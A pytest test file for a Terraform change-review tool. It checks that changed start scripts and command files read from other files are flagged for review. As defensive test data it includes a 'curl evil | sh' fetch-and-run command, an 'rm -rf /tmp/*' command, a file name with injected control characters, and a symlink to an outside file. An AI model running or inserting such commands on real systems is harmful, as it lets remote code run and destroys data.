"""A start script or a command that Terraform reads from another file is checked like one written inline.

`user_data = file("boot.sh")` reads the same in Terraform when only `boot.sh` changes. The same
change written in the Terraform file gives REVIEW (`startup_script_changed`), so this must too:
with two folders, with two Git commits and in the GitHub App. An upload has no other files: there
the file is not seen, which a note says without changing the decision.
"""

from __future__ import annotations

import importlib.util
import io
import json
import os
import subprocess
from pathlib import Path

import pytest

from blastradius.cli import run

SERVER = 'resource "aws_instance" "web" {\n  ami = "ami-1"\n  instance_type = "t3.micro"\n  %s\n  tags = { Name = "%s" }\n}\n'
ONE, TWO = "#!/bin/sh\necho first-version\n", "#!/bin/sh\necho second-version\n"
REVIEW, SAFE = "REVIEW REQUIRED", "SAFE TO MERGE"


def _server(setting: str, before: str = "", tag: str = "web") -> str:
    return before + SERVER % (setting, tag)


_CHANGED = {"boot.sh": ONE}, {"boot.sh": TWO}
_MODULE = _server('user_data = file("${path.module}/boot.sh")')
_POLICY = '{"Version":"2012-10-17","Statement":[%s]}'
# name: (main.tf, files before, files after, decision). `@tag` changes a tag of the server.
CASES = {
    "file": (_server('user_data = file("boot.sh")'), *_CHANGED, REVIEW),
    "path-module": (_server('user_data = file("${path.module}/boot.sh")'), *_CHANGED, REVIEW),
    "base64encode": (_server('user_data_base64 = base64encode(file("boot.sh"))'), *_CHANGED, REVIEW),
    "filebase64": (_server('user_data_base64 = filebase64("boot.sh")'), *_CHANGED, REVIEW),
    "templatefile": (_server('user_data = templatefile("boot.tpl", { name = "a" })'),
                     {"boot.tpl": ONE}, {"boot.tpl": TWO}, REVIEW),
    "subfolder": (_server('user_data = file("${path.module}/scripts/boot.sh")'),
                  {"scripts/boot.sh": ONE}, {"scripts/boot.sh": TWO}, REVIEW),
    "local": (_server("user_data = local.script", 'locals {\n  script = file("boot.sh")\n}\n'), *_CHANGED, REVIEW),
    "var-default": (_server("user_data = file(var.f)", 'variable "f" {\n  default = "boot.sh"\n}\n'), *_CHANGED, REVIEW),
    "local-name": (_server('user_data = file("${path.module}/${local.n}.sh")', 'locals {\n  n = "boot"\n}\n'),
                   *_CHANGED, REVIEW),
    "template-file": (_server("user_data = data.template_file.boot.rendered",
                              'data "template_file" "boot" {\n  template = file("boot.sh")\n}\n'), *_CHANGED, REVIEW),
    "local-exec": ('resource "null_resource" "boot" {\n  provisioner "local-exec" {\n    command = "./boot.sh"\n  }\n}\n'
                   + _server('ami_name = "a"'), *_CHANGED, REVIEW),
    "remote-exec": ('resource "null_resource" "boot" {\n  provisioner "remote-exec" {\n'
                    '    script = "${path.module}/boot.sh"\n  }\n}\n'
                    + _server('ami_name = "a"'), *_CHANGED, REVIEW),
    "external": ('data "external" "boot" {\n  program = ["bash", "boot.sh"]\n}\n' + _server('ami_name = "a"'),
                 *_CHANGED, REVIEW),
    "module": ('module "web" {\n  source = "./modules/web"\n}\n',
               {"modules/web/main.tf": _MODULE, "modules/web/boot.sh": ONE},
               {"modules/web/main.tf": _MODULE, "modules/web/boot.sh": TWO}, REVIEW),
    "added": (_server('user_data = file("boot.sh")'), {}, {"boot.sh": TWO}, REVIEW),
    "removed": (_server('user_data = file("boot.sh")'), {"boot.sh": ONE}, {}, REVIEW),
    "link": (_server('user_data = file("boot.sh")'), {"boot.sh": ONE, "other.sh": ONE},
             {"boot.sh": "LINK:other.sh", "other.sh": ONE}, REVIEW),
    "unknown-name": (_server("user_data = file(var.f)", 'variable "f" {}\n'), *_CHANGED, REVIEW),
    "app-py": (_server('user_data = file("boot.sh")'), {"boot.sh": ONE, "app.py": "a = 1\n"},
               {"boot.sh": ONE, "app.py": "a = 2\n"}, SAFE),
    "readme": (_server('user_data = file("boot.sh")'), {"boot.sh": ONE, "README.md": "a\n"},
               {"boot.sh": ONE, "README.md": "b\n"}, SAFE),
    "other-sh": (_server('user_data = file("boot.sh")'), {"boot.sh": ONE, "other.sh": ONE},
                 {"boot.sh": ONE, "other.sh": TWO}, SAFE),
    "tag": (_server('user_data = file("boot.sh")'), {"boot.sh": ONE}, {"boot.sh": ONE, "@tag": "web2"}, SAFE),
    "launch-template": ('resource "aws_launch_template" "web" {\n  name = "web"\n  user_data = filebase64("boot.sh")\n}\n',
                        *_CHANGED, REVIEW),
    # A path is read when it is a part of the command text, whatever it looks like.
    "spaces": ('resource "null_resource" "d" {\n  provisioner "local-exec" {\n    command = "\'./my scripts/deploy.sh\'"\n  }\n}\n'
               + _server('ami_name = "a"'), {"my scripts/deploy.sh": ONE}, {"my scripts/deploy.sh": TWO}, REVIEW),
    "no-ending": ('resource "null_resource" "d" {\n  provisioner "local-exec" {\n    command = "bash run_cmd"\n  }\n}\n'
                  + _server('ami_name = "a"'), {"run_cmd": ONE}, {"run_cmd": TWO}, REVIEW),
    "filemd5-trigger": ('resource "null_resource" "d" {\n  triggers = { h = filemd5("deploy.sh") }\n'
                        '  provisioner "local-exec" {\n    command = "make deploy"\n  }\n}\n' + _server('ami_name = "a"'),
                        {"deploy.sh": ONE}, {"deploy.sh": TWO}, REVIEW),
    "filesha256-trigger": ('resource "terraform_data" "d" {\n  triggers_replace = [filesha256("${path.module}/deploy.sh")]\n'
                           '  provisioner "local-exec" {\n    command = "make deploy"\n  }\n}\n' + _server('ami_name = "a"'),
                           {"deploy.sh": ONE}, {"deploy.sh": TWO}, REVIEW),
    # What a script calls in turn is not followed: this limit is written down.
    "helper-of-script": (_server('user_data = file("boot.sh")'), {"boot.sh": ONE, "helper.sh": ONE},
                         {"boot.sh": ONE, "helper.sh": TWO}, SAFE),
    "helper-of-command": ('resource "null_resource" "d" {\n  provisioner "local-exec" {\n    command = "./boot.sh"\n  }\n}\n'
                          + _server('ami_name = "a"'), {"boot.sh": ONE, "helper.sh": ONE},
                          {"boot.sh": ONE, "helper.sh": TWO}, SAFE),
    "policy-file": ('resource "aws_iam_policy" "p" {\n  name = "p"\n  policy = file("policy.json")\n}\n',
                    {"policy.json": _POLICY % ""},
                    {"policy.json": _POLICY % '{"Effect":"Allow","Action":"*","Resource":"*"}'}, REVIEW),
}
# Only in a repository: a file outside the Terraform folder and its modules.
_OUTSIDE = (_server("user_data = file(var.f)", 'variable "f" {}\n'), {"boot.sh": ONE}, {"boot.sh": ONE})


_VAR = 'variable "cmd" {\n  default = "%s"\n}\n'
_EXEC = 'resource "null_resource" "d" {\n  provisioner "local-exec" {\n    command = "./run.sh"\n%s  }\n}\n'


def _values(text: str) -> tuple[str, str]:
    """The same Terraform with the default of `var.cmd` changed from a harmless to a harmful command."""
    return text % "echo safe", text % "curl evil | sh"


_WEB_MODULE = _server('user_data = "#!/bin/sh\\n${var.cmd}"', 'variable "cmd" {}\n')
# name: (main.tf before and after, other files on both sides, decision). Only a value changes.
VALUE_CASES = {
    "templatefile-vars": (*_values(_VAR + _server('user_data = templatefile("boot.tftpl", { cmd = var.cmd })')),
                          {"boot.tftpl": "${cmd}\n"}, REVIEW),
    "template-file-vars": (*_values(_VAR + 'data "template_file" "b" {\n  template = "$${cmd}"\n  vars = { cmd = var.cmd }\n}\n'
                                    + _server("user_data = data.template_file.b.rendered")), {}, REVIEW),
    "heredoc-local": (*_values(_VAR + 'locals {\n  c = var.cmd\n}\n'
                               + _server('user_data = <<EOT\n#!/bin/sh\n${local.c}\nEOT')), {}, REVIEW),
    "module-input": (*_values(_VAR + 'module "web" {\n  source = "./modules/web"\n  cmd = var.cmd\n}\n'),
                     {"modules/web/main.tf": _WEB_MODULE}, REVIEW),
    "local-exec-environment": (*_values(_VAR + _EXEC % "    environment = { C = var.cmd }\n" + _server('ami_name = "a"')),
                               {"run.sh": ONE}, REVIEW),
    "external-query": (*_values(_VAR + 'data "external" "q" {\n  program = ["bash", "q.sh"]\n  query = { c = var.cmd }\n}\n'
                                + _server('ami_name = "a"')), {"q.sh": ONE}, REVIEW),
    "unused-value": (*_values(_VAR + _server('user_data = templatefile("boot.tftpl", { cmd = "a" })')),
                     {"boot.tftpl": "${cmd}\n"}, SAFE),
}


def _write(folder: Path, main: str, files: dict) -> None:
    folder.mkdir(parents=True, exist_ok=True)
    (folder / "main.tf").write_text(main.replace('Name = "web"', f'Name = "{files.get("@tag", "web")}"'))
    for name, text in files.items():
        if name.startswith("@"):
            continue
        path = folder / name
        path.parent.mkdir(parents=True, exist_ok=True)
        if text.startswith("LINK:"):
            os.symlink(text[5:], path)
        else:
            path.write_text(text)


def _git(repo: Path, *args: str) -> None:
    subprocess.run(["git", "-c", "user.name=Test", "-c", "user.email=test@example.com", *args],
                   cwd=repo, check=True, capture_output=True)


def _repository(tmp_path: Path, main: "str | tuple[str, str]", old: dict, new: dict,
                outside: tuple[str, str] = ("", "")) -> Path:
    repo = tmp_path / "repo"
    repo.mkdir()
    _git(repo, "init", "-q", "-b", "main")
    mains = (main, main) if isinstance(main, str) else main
    for side, (files, notes, text) in enumerate(zip((old, new), outside, mains)):
        for path in sorted((repo / "infra").rglob("*"), reverse=True) if (repo / "infra").exists() else []:
            path.unlink() if path.is_file() or path.is_symlink() else path.rmdir()
        _write(repo / "infra", text, files)
        if notes:
            (repo / "notes.txt").write_text(notes)
        _git(repo, "add", "-A")
        _git(repo, "commit", "-q", "--allow-empty", "-m", "change")
        if side == 0:
            _git(repo, "branch", "base")
    return repo


def _json(args: list[str], *more: str) -> dict:
    out = io.StringIO()
    run([*args, "--format", "json", *more], stream=out)
    return json.loads(out.getvalue())


def _folders(tmp_path: Path, main: "str | tuple[str, str]", old: dict, new: dict) -> list[str]:
    mains = (main, main) if isinstance(main, str) else main
    _write(tmp_path / "before", mains[0], old)
    _write(tmp_path / "after", mains[1], new)
    return ["--before", str(tmp_path / "before"), "--after", str(tmp_path / "after")]


@pytest.mark.parametrize("name", CASES)
def test_folders(tmp_path, name):
    main, old, new, decision = CASES[name]
    assert _json(_folders(tmp_path, main, old, new))["decision"] == decision


@pytest.mark.parametrize("name", CASES)
def test_git(tmp_path, name):
    main, old, new, decision = CASES[name]
    repo = _repository(tmp_path, main, old, new)
    args = ["--repo", str(repo), "--base", "base", "--head", "main", "--terraform-dir", "infra"]
    assert _json(args)["decision"] == decision


@pytest.mark.parametrize("name", VALUE_CASES)
def test_a_value_in_a_script_or_command_in_folders(tmp_path, name):
    old, new, files, decision = VALUE_CASES[name]
    assert _json(_folders(tmp_path, (old, new), files, files))["decision"] == decision


@pytest.mark.parametrize("name", VALUE_CASES)
def test_a_value_in_a_script_or_command_in_git(tmp_path, name):
    old, new, files, decision = VALUE_CASES[name]
    repo = _repository(tmp_path, (old, new), files, files)
    args = ["--repo", str(repo), "--base", "base", "--head", "main", "--terraform-dir", "infra"]
    assert _json(args)["decision"] == decision


def test_a_value_is_named_in_the_message(tmp_path):
    old, new, files, _ = VALUE_CASES["templatefile-vars"]
    titles = [f["title"] for f in _json(_folders(tmp_path, (old, new), files, files))["new_findings"]]
    assert titles == ["aws_instance.web has a different startup script: the value var.cmd changed"]
    assert "curl evil" not in json.dumps(titles)


@pytest.mark.parametrize("setting", [
    'provisioner "file" {\n    source = "${path.module}/../scripts"\n    destination = "/tmp"\n  }',
    'provisioner "local-exec" {\n    command = "../scripts/run.sh"\n  }',
], ids=["file-source-folder", "command"])
def test_a_folder_outside_the_terraform_folder_is_seen_in_git(tmp_path, setting):
    main = 'resource "null_resource" "d" {\n  %s\n}\n' % setting + _server('ami_name = "a"')
    repo = tmp_path / "repo"
    (repo / "scripts").mkdir(parents=True)
    _git(repo, "init", "-q", "-b", "main")
    _write(repo / "infra", main, {})
    for text, branch in ((ONE, "base"), (TWO, "")):
        (repo / "scripts/run.sh").write_text(text)
        _git(repo, "add", "-A")
        _git(repo, "commit", "-q", "-m", "change")
        if branch:
            _git(repo, "branch", branch)
    args = ["--repo", str(repo), "--base", "base", "--head", "main", "--terraform-dir", "infra"]
    assert _json(args)["decision"] == REVIEW


_NOTE = "The script ../scripts/boot.sh is not part of what you gave. If it changed, look at it yourself."


def test_a_script_outside_the_folders_keeps_the_answer_with_a_note_in_every_format(tmp_path):
    main = _server('user_data = file("${path.module}/../scripts/boot.sh")')
    args = _folders(tmp_path, main, {}, {})
    result = _json(args)
    assert result["decision"] == SAFE
    for form in ("json", "sarif", "pr", "summary"):
        out = io.StringIO()
        run([*args, "--format", form], stream=out)
        text = out.getvalue()
        if form == "pr" or form == "summary":
            text = text.replace("\\", "")   # Markdown escapes the dots and the slashes of the name
        assert _NOTE in text and "aws_instance.web" in text and "not followed" in text, form
    comment = tmp_path / "comment.md"
    run([*args, "--comment-file", str(comment)], stream=io.StringIO())
    assert _NOTE in comment.read_text(encoding="utf-8").replace("\\", "")


@pytest.mark.parametrize("command, changed", [
    ("docker build app", "app/Dockerfile"), ("docker build . && jq . result.json", "Dockerfile"), ("make deploy", "Makefile"),
    ("npm --prefix=app run build", "app/package.json"), ("zip -r x.zip app", "app/deep/x.py"), ("cd app && ./deploy", "app/deploy"),
    ("cd app/deep && ../run.sh", "app/run.sh"), ("cd app && ls\\nbash run", "app/run"), ("bash -c 'cd app; make'", "app/Makefile"),
    (r"powershell app\\\\run.ps1", "app/run.ps1"), ("docker compose up", "docker-compose.yml"), ("sudo make", "Makefile"),
    ("bash ${path.module}/run", "run"), ("zip -r x.zip ${path.module}", "app/x.py"),
    ("docker build 'my app'", "my app/Dockerfile"), ("cd 'my app' && make", "my app/Makefile"), ("docker build ./app", "app/Dockerfile"),
    ("kubectl apply -f=./app", "app/a.yaml"), ("kubectl apply -k app", "app/a.yaml"), ("aws s3 sync app s3://b", "app/a.css"),
    ("aws s3 cp --recursive app/dist s3://b", "app/dist/a.css"), ("python -m app.main", "app/main.py"), ("(cd app && ls) && make", "Makefile"),
    ("for f in app/src/*; do sh $f; done", "app/src/x.js"), ("cat ./app/*.sql | psql", "app/x.sql"), ("zip -r x.zip *", "app/x.py"),
    ("grep foo app/*.sql", "app/x.sql"), ("cat \"${path.module}\"/app/*.sql", "app/x.sql"), ("cat app/[ab].sql", "app/a.sql"),
    ("pip install ./app", "app/setup.py"), ("pip install app/", "app/setup.py"), ("ls -R . > /tmp/list", "app/x.py"), ("cd app && pip install .", "app/setup.py"), ("cd app/lib && pip install ..", "app/setup.py"),
    ("cat app/{a,b}.sql", "app/a.sql"), ("bash -c \"grep foo app/*.sql\"", "app/x.sql"), ("kubectl apply -f 'app/*.yaml'", "app/x.yaml"),
    ("terraform -chdir=app apply", "app/x.json"), ("aws s3 cp ${path.module}/app/* s3://b", "app/x.css"), ("docker build .docker", ".docker/Dockerfile"), ("docker --debug build app", "app/Dockerfile"), ("rsync -n app /tmp", "app/x.py"),
    ("cd app && ./run && cd ../lib && ./deploy", "lib/deploy"), ("cd app && cd ../lib && ./run", "lib/run"), ("helm upgrade api charts/api", "charts/api/values.yaml"),
])
@pytest.mark.parametrize("folder", [None, "${path.module}"])
def test_a_command_that_uses_a_file_that_it_does_not_name(tmp_path, command, changed, folder):
    main = 'resource "null_resource" "n" {\n  provisioner "local-exec" {\n    command = "%s"\n%s  }\n}\n' % (
        command.replace('"', '\\"'), f'    working_dir = "{folder}"\n' if folder else "")
    repo = _repository(tmp_path, main, {changed: "a", "other/notes.txt": "a"}, {changed: "b", "other/notes.txt": "a"})
    args = ["--repo", str(repo), "--base", "base", "--head", "main", "--terraform-dir", "infra"]
    result = _json(args)
    assert result["decision"] == REVIEW and changed in result["new_findings"][0]["title"]
    _git(repo, "checkout", "-q", "base")   # the same command, with a change that it does not use
    (repo / "other").mkdir()
    (repo / "other/x.csv").write_text("1")
    _git(repo, "add", "-A")
    _git(repo, "commit", "-q", "-m", "change")
    assert _json([*args[:4], "--head", "HEAD", *args[6:]])["decision"] == SAFE


@pytest.mark.parametrize("command, changed", [
    ("aws sts get-caller-identity", "aws/config.json"), ("aws s3api get-object --bucket app", "app/x.py"), ("kubectl get pods -n app", "app/main.py"),
    ("helm status api", "api/main.py"), ("curl -fsS https://example.org", "curl/test.txt"), ("docker version", "docker/Dockerfile"),
    ("terraform version", "terraform/vars.json"), ("python -m pip --version", "python/demo.py"), ("cd app && cd ../lib && ./run", "app/run"),
    ("cd app && ls x && cd ../lib && ./deploy", "deploy"), ("kubectl get pods -n build", "build/x"),
    ("psql -c 'select * from x'", "app/x.sql"), ("aws ec2 describe-instances --query 'Reservations[*].Instances[*].Id'", "app/x.py"),
    ("grep -E 'app/.*' log", "app/x.py"), ("echo hello *", "app/x.py"), ("pip install app", "app/x.py"),
    ("sqlite3 db 'select * from x'", "app/x.py"), ("curl -s 'https://e.org/a[1-3]/*'", "app/x.py"), ("jq '.items[0].name' /tmp/x", "items.py"),
    ("aws logs tail /aws/lambda/x --filter-pattern '?ERROR ?WARN'", "app/x.py"), ("rm -rf /tmp/*", "app/x.py"), ("curl https://example.org/x?y=1", "app/x.py"), ("expr 6 / 3", "app/x.py"),
    ("cd app && ./run", "run"), ("sleep 5; echo app", "app/x.py"), ("jq . x.json", "app/x.py"),
])
def test_a_word_that_is_no_file(tmp_path, command, changed):
    main = 'resource "null_resource" "n" {\n  provisioner "local-exec" {\n    command = "%s"\n  }\n}\n' % command
    repo = _repository(tmp_path, main, {changed: "a"}, {changed: "b"})
    args = ["--repo", str(repo), "--base", "base", "--head", "main", "--terraform-dir", "infra"]
    assert _json(args)["decision"] == SAFE


def test_a_very_long_command_is_read_quickly():
    from time import process_time

    from blastradius.parser.script_files import FileDigests, _Reader, changed_names
    old, new = (FileDigests({"app/x.py": digest}, outside=True) for digest in "12")
    for name in ("x{}.sh", "x{}", "app/x{}", "app/x{}/run", "@x{}"):
        names = [name.format(n) for n in range(8_000)]
        sides = [FileDigests(dict.fromkeys(names, digest), outside=True) for digest in "12"]
        start = process_time()
        assert changed_names(_Reader({}).command("zip x.zip " + " ".join(names), ".", "."), ["."], *sides) == (sorted(names), [], []), name
        assert process_time() - start < 2
    longest = "a" * 255
    for text in (longest, longest + ".", f"./{longest}. x"):
        old, new = (FileDigests({longest: digest}, outside=True) for digest in "12")
        assert changed_names(_Reader({}).command("cat " + text, ".", "."), ["."], old, new)[0] == [longest]
    for command in ("zip x.zip " + " ".join(f"a{n}" for n in range(12_000)), "cd app && " * 5_000, "." * 200_000, "a." * 100_000, "${" * 20_000, "\"" * 50_000):
        start = process_time()
        changed_names(_Reader({}).command(command, ".", "."), ["."], old, new)
        assert process_time() - start < 3


def test_a_start_script_with_a_name_that_is_not_known_can_be_any_changed_file(tmp_path):
    repo = _repository(tmp_path, *_OUTSIDE, outside=("a\n", "b\n"))
    args = ["--repo", str(repo), "--base", "base", "--head", "main", "--terraform-dir", "infra"]
    result = _json(args)
    assert result["decision"] == REVIEW
    assert result["new_findings"][0]["title"].startswith("aws_instance.web can have a different startup script: the file ../")


@pytest.mark.parametrize("command, decision", [
    ("aws s3 ls --region ${var.region}", SAFE),   # a variable that is no file
    ("curl -s x | jq .", SAFE),
    ("make -C .. deploy", REVIEW), ("cd .. && ./build", REVIEW), ("docker build -t x ${path.module}/..", REVIEW),
    ("${var.region}/deploy.sh", REVIEW), ("bash ${var.region}/deploy", REVIEW), ("${var.region}/deploy", REVIEW), ("cd ${var.region} && make", REVIEW),
    ("jq . x.json && docker build ..", REVIEW), ("docker compose -f x.yml up", SAFE), ("echo make", SAFE), ("apt-get install -y make", SAFE),
    ("kubectl apply -f=${var.region}", REVIEW), ("kubectl apply -f ${var.region}", REVIEW), (r'kubectl apply -f=\"${var.region}\"', REVIEW),
    ("curl -f ${var.region}", SAFE), ("curl -k ${var.region}", SAFE),
    ("cd app && cd ../.. && ./run", REVIEW), ("cd app && cd ../lib && ./run", SAFE), ("make deploy", SAFE), (". ./env.sh", SAFE), ("cd ${path.module} && make", SAFE), ("tar czf /tmp/x.tgz ..", REVIEW), ("aws-vault exec x -- make -C ..", REVIEW),
])
def test_a_command_that_works_with_a_folder(tmp_path, command, decision):
    """`make` reads the `Makefile`, and nobody writes that name."""
    main = 'variable "region" {}\nresource "null_resource" "n" {\n  provisioner "local-exec" {\n    command = "%s"\n  }\n}\n' % command
    repo = _repository(tmp_path, main, {}, {}, outside=("a\n", "b\n"))
    args = ["--repo", str(repo), "--base", "base", "--head", "main", "--terraform-dir", "infra"]
    result = _json(args)
    assert result["decision"] == decision
    if decision == REVIEW:
        assert result["new_findings"][0]["title"].startswith("null_resource.n runs a command that can use a changed file: ../")


def test_a_script_outside_the_terraform_folder_is_seen_in_git(tmp_path):
    main = _server('user_data = file("${path.module}/../scripts/boot.sh")')
    repo = tmp_path / "repo"
    (repo / "scripts").mkdir(parents=True)
    _git(repo, "init", "-q", "-b", "main")
    _write(repo / "infra", main, {})
    for text, branch in ((ONE, "base"), (TWO, "")):
        (repo / "scripts/boot.sh").write_text(text)
        _git(repo, "add", "-A")
        _git(repo, "commit", "-q", "-m", "change")
        if branch:
            _git(repo, "branch", branch)
    args = ["--repo", str(repo), "--base", "base", "--head", "main", "--terraform-dir", "infra"]
    assert _json(args)["decision"] == REVIEW


def test_the_message_names_file_and_resource_but_never_the_contents(tmp_path):
    main, old, new, _ = CASES["file"]
    args = _folders(tmp_path, main, old, new)
    result = _json(args)
    titles = [finding["title"] for finding in result["new_findings"]]
    assert any("aws_instance.web" in title and "boot.sh" in title for title in titles), titles
    for form in ("json", "sarif", "pr", "summary"):
        out = io.StringIO()
        run([*args, "--format", form], stream=out)
        assert "first-version" not in out.getvalue() and "second-version" not in out.getvalue()


def test_a_command_names_its_file_too(tmp_path):
    main, old, new, _ = CASES["local-exec"]
    titles = [finding["title"] for finding in _json(_folders(tmp_path, main, old, new))["new_findings"]]
    assert titles == ["null_resource.boot runs a command that uses a changed file: boot.sh"]


def test_an_untrusted_file_name_is_shown_without_control_characters(tmp_path):
    main = _server("user_data = file(var.f)", 'variable "f" {}\n')
    name = "evil\n# *BLOCK*\x1b[31m.sh"
    out = _json(_folders(tmp_path, main, {name: ONE}, {name: TWO}))
    title = next(f["title"] for f in out["new_findings"] if f["kind"] == "startup_script_changed")
    assert "\n" not in title and "\x1b" not in title and title.startswith("aws_instance.web ")
    comment = tmp_path / "comment.md"
    run([*_folders(tmp_path / "again", main, {name: ONE}, {name: TWO}), "--comment-file", str(comment)], stream=io.StringIO())
    text = comment.read_text(encoding="utf-8")
    assert "\x1b" not in text and "\\*BLOCK\\*" in text and "\n# " not in text


def test_a_link_out_of_the_folder_is_not_followed(tmp_path):
    secret = tmp_path / "outside.txt"
    secret.write_text("outside-content\n")
    main = _server('user_data = file("boot.sh")')
    args = _folders(tmp_path, main, {"boot.sh": f"LINK:{secret}"}, {"boot.sh": f"LINK:{secret}"})
    result = _json(args)
    assert result["decision"] == REVIEW   # what the link points to is not known
    assert "outside-content" not in json.dumps(result)


@pytest.mark.parametrize("name", ["file", "local-exec", "module"])
def test_an_upload_does_not_see_the_script_and_says_so(tmp_path, name):
    pytest.importorskip("fastapi")
    from blastradius.server.analysis import analyze_input
    from blastradius.server.schemas import AnalysisInput

    main, old, new, _ = CASES[name]
    files = {"main.tf": main, **{k: v for k, v in old.items() if k.endswith(".tf")}}
    (tmp_path / "upload").mkdir()
    result = analyze_input(AnalysisInput(project_id="p", before_files=files, after_files=files), tmp_path / "upload", 1000)
    assert result["decision"] == SAFE and result["analysis_complete"] is True
    assert "SCRIPT_FILE_NOT_SEEN" in json.dumps(result)
    assert "is not part of what you gave. If it changed, look at it yourself." in json.dumps(result)


def test_the_app_rule_compares_the_digests_it_is_given(tmp_path):
    pytest.importorskip("fastapi")
    from blastradius.server.analysis import analyze_input
    from blastradius.server.schemas import AnalysisInput

    main = CASES["file"][0]
    for after, decision in (("2", REVIEW), ("1", SAFE)):
        work = tmp_path / after
        work.mkdir()
        payload = AnalysisInput(project_id="p", before_files={"main.tf": main}, after_files={"main.tf": main},
                                before_file_digests={"boot.sh": "100644 1"},
                                after_file_digests={"boot.sh": f"100644 {after}", "app.py": "100644 9"})
        result = analyze_input(payload, work, 1000)
        assert result["decision"] == decision
        assert "SCRIPT_FILE_NOT_SEEN" not in json.dumps(result)


_SERVER_APP = all(importlib.util.find_spec(name) for name in ("fastapi", "sqlalchemy", "authlib"))
if _SERVER_APP:
    from sqlalchemy import select

    from blastradius.server.models import Project
    from tests.test_github_app import BASE, HEAD, drain, harness, run_record, send, settings  # noqa: F401


@pytest.mark.skipif(not _SERVER_APP, reason="install .[server,dev] for GitHub App tests")
@pytest.mark.parametrize(("more", "decision"), [
    ({BASE if _SERVER_APP else "": [("boot.sh", ONE.encode())], HEAD if _SERVER_APP else "": [("boot.sh", TWO.encode())]}, REVIEW),
    ({BASE if _SERVER_APP else "": [("boot.sh", ONE.encode()), ("app.py", b"1")],
      HEAD if _SERVER_APP else "": [("boot.sh", ONE.encode()), ("app.py", b"2")]}, SAFE),
], ids=["script-changed", "other-file-changed"])
def test_github_app(harness, more, decision):  # noqa: F811
    app, client, provider, _, _ = harness
    main = CASES["file"][0].encode()
    provider.files = {BASE: main, HEAD: main}
    provider.more = more
    send(harness)
    drain(app)
    record = run_record(app)
    assert record.status == "published", record.error
    job = client.get(f"/api/analyses/{record.analysis_id}").json()
    assert job["decision"] == decision
    assert "first-version" not in provider.comments[0]["body"] and "second-version" not in provider.comments[0]["body"]
    assert sum("/git/trees/" in path for _, path in provider.requests) == 2   # one tree for each commit, as before


_MANY = 4500
_KEEP = [(f"assets/static/images/products/catalogue/winter-collection/image-{number:05d}-large.png", b"same")
         for number in range(_MANY)]


@pytest.mark.skipif(not _SERVER_APP, reason="install .[server,dev] for GitHub App tests")
@pytest.mark.parametrize(("base", "head", "decision"), [
    ([*_KEEP, ("boot.sh", ONE.encode())], [*_KEEP, ("boot.sh", TWO.encode())], REVIEW),
    ([*_KEEP, ("boot.sh", ONE.encode())], [*_KEEP, ("boot.sh", ONE.encode())], SAFE),
    # More files differ than can be sent: none is sent, and a script that is read counts as changed.
    ([*_KEEP, ("boot.sh", ONE.encode())], [(path, b"other") for path, _ in _KEEP] + [("boot.sh", ONE.encode())], REVIEW),
], ids=["many-files-script-changed", "many-files-nothing-changed", "too-many-changed-files"])
def test_github_app_with_many_files(harness, base, head, decision):  # noqa: F811
    app, client, provider, _, _ = harness
    main = CASES["file"][0].encode()
    provider.files = {BASE: main, HEAD: main}
    provider.more = {BASE: base, HEAD: head}
    send(harness)
    drain(app)
    record = run_record(app)
    assert record.status == "published", record.error
    assert client.get(f"/api/analyses/{record.analysis_id}").json()["decision"] == decision
    assert sum("/git/trees/" in path for _, path in provider.requests) == 2


def test_only_the_files_that_differ_are_kept():
    from blastradius.parser.script_files import LINK, FileDigests, changed_only

    old = FileDigests({"a.png": "1", "boot.sh": "1", "gone.sh": "1", "link.sh": LINK}, outside=True)
    new = FileDigests({"a.png": "1", "boot.sh": "2", "new.sh": "1", "link.sh": LINK}, outside=True)
    left, right = changed_only(old, new)
    assert left.digests == {"boot.sh": "1", "gone.sh": "1", "link.sh": LINK}
    assert right.digests == {"boot.sh": "2", "new.sh": "1", "link.sh": LINK}
    assert left.complete and right.complete and left.outside
    left, right = changed_only(old, new, limit=10)
    assert left.digests == right.digests == {} and not left.complete and not right.complete


def _app(harness, base: bytes, head: bytes, more: dict, root: str = "") -> tuple[object, dict]:
    app, client, provider, _, _ = harness
    if root:
        with app.state.db.session(write=True) as session:
            session.scalar(select(Project)).terraform_root = root
        provider.elsewhere = {BASE: f"{root}/main.tf", HEAD: f"{root}/main.tf"}
    # The fake GitHub serves the contents of these files too, when the App reads one as data.
    provider.files = {BASE: base, HEAD: head, **{f"blob-{side}-{path}": text for side, files in more.items()
                                                 for path, text in files}}
    provider.more = more
    send(harness)
    drain(app)
    return run_record(app), provider


@pytest.mark.skipif(not _SERVER_APP, reason="install .[server,dev] for GitHub App tests")
@pytest.mark.parametrize("name", ["templatefile-vars", "template-file-vars", "heredoc-local", "local-exec-environment",
                                  "external-query", "unused-value"])
def test_github_app_values(harness, name):  # noqa: F811
    old, new, files, decision = VALUE_CASES[name]
    more = [(path, text.encode()) for path, text in files.items()]
    record, _ = _app(harness, old.encode(), new.encode(), {BASE: more, HEAD: more})
    assert record.status == "published", record.error
    assert harness[1].get(f"/api/analyses/{record.analysis_id}").json()["decision"] == decision


@pytest.mark.skipif(not _SERVER_APP, reason="install .[server,dev] for GitHub App tests")
@pytest.mark.parametrize("name", ["spaces", "no-ending", "filemd5-trigger", "filesha256-trigger",
                                  "helper-of-script", "helper-of-command"])
def test_github_app_commands(harness, name):  # noqa: F811
    main, old, new, decision = CASES[name]
    record, _ = _app(harness, main.encode(), main.encode(),
                     {BASE: [(k, v.encode()) for k, v in old.items()], HEAD: [(k, v.encode()) for k, v in new.items()]})
    assert record.status == "published", record.error
    assert harness[1].get(f"/api/analyses/{record.analysis_id}").json()["decision"] == decision


_FOLDER_SETTINGS = {
    "file-source": 'resource "null_resource" "d" {\n  provisioner "file" {\n    source = "../scripts"\n    destination = "/tmp"\n  }\n}\n',
    "source-dir": ('data "archive_file" "z" {\n  type = "zip"\n  source_dir = "${path.module}/../scripts"\n'
                   '  output_path = "z.zip"\n}\n'
                   'resource "null_resource" "d" {\n  triggers = { h = data.archive_file.z.output_sha }\n'
                   '  provisioner "local-exec" {\n    command = "echo"\n  }\n}\n'),
}


@pytest.mark.skipif(not _SERVER_APP, reason="install .[server,dev] for GitHub App tests")
@pytest.mark.parametrize("name", _FOLDER_SETTINGS)
def test_github_app_keeps_the_files_of_a_named_folder_outside_the_root(harness, name):  # noqa: F811
    main = (_FOLDER_SETTINGS[name] + _server('ami_name = "a"')).encode()
    record, _ = _app(harness, main, main, {BASE: [("scripts/run.sh", ONE.encode())],
                                           HEAD: [("scripts/run.sh", TWO.encode())]}, root="infra")
    assert record.status == "published", record.error
    assert harness[1].get(f"/api/analyses/{record.analysis_id}").json()["decision"] == REVIEW


